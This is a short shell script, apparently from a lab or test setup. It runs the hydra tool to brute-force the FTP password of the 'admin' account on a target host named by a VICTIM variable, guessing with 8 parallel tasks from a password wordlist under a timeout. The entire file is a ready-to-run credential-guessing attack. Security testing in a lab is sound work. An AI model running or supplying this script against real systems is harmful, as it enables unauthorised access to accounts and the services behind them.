#!/bin/sh
# FTP password brute force with hydra (8 parallel tasks) against user admin.
set -u
T=${VICTIM:?VICTIM not set}
timeout "${BRUTE_SECONDS:-90}" hydra -I -q -l admin -P /lab/passwords.txt -t 8 "ftp://$T" || true
